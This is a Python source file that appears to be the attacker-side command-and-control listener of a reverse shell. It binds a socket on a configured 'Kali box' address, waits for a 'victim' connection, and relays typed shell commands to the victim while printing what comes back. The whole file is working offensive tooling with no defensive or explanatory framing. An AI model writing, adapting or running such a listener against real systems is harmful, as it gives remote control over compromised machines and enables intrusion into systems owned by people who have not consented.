import json
import socket

import config

C2_LISTENER_IP = config.KALI_BOX_IP
C2_LISTENER_PORT = config.LISTENER_PORT
RECV_BUFFER_SIZE = 1024


# Communication primitives
def send(data):
    serialized_output = json.dumps(data)
    victim_connection.send(serialized_output.encode('utf-8'))


def receive():
    serialized_output = ''
    while True:
        try:
            serialized_output += victim_connection.recv(RECV_BUFFER_SIZE).decode('utf-8')
            return json.loads(serialized_output)
        except ValueError:
            continue


# Connection setup
def server(listener_ip, listener_port):
    global victim_connection
    listener_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener_socket.bind((listener_ip, listener_port))
    listener_socket.listen(0)
    print(f'Listening for incoming connections on {listener_ip}:{listener_port}...')
    victim_connection, victim_address = listener_socket.accept()
    print(f'Got connection from {victim_address}')


# Main interaction loop
def run():
    while True:
        command = input('Shell#: ')
        send(command)
        command_output = receive().encode('utf-8')
        print(command_output.decode('utf-8'))


# Orchestration
def main():
    server(C2_LISTENER_IP, C2_LISTENER_PORT)
    run()


if __name__ == '__main__':
    main()
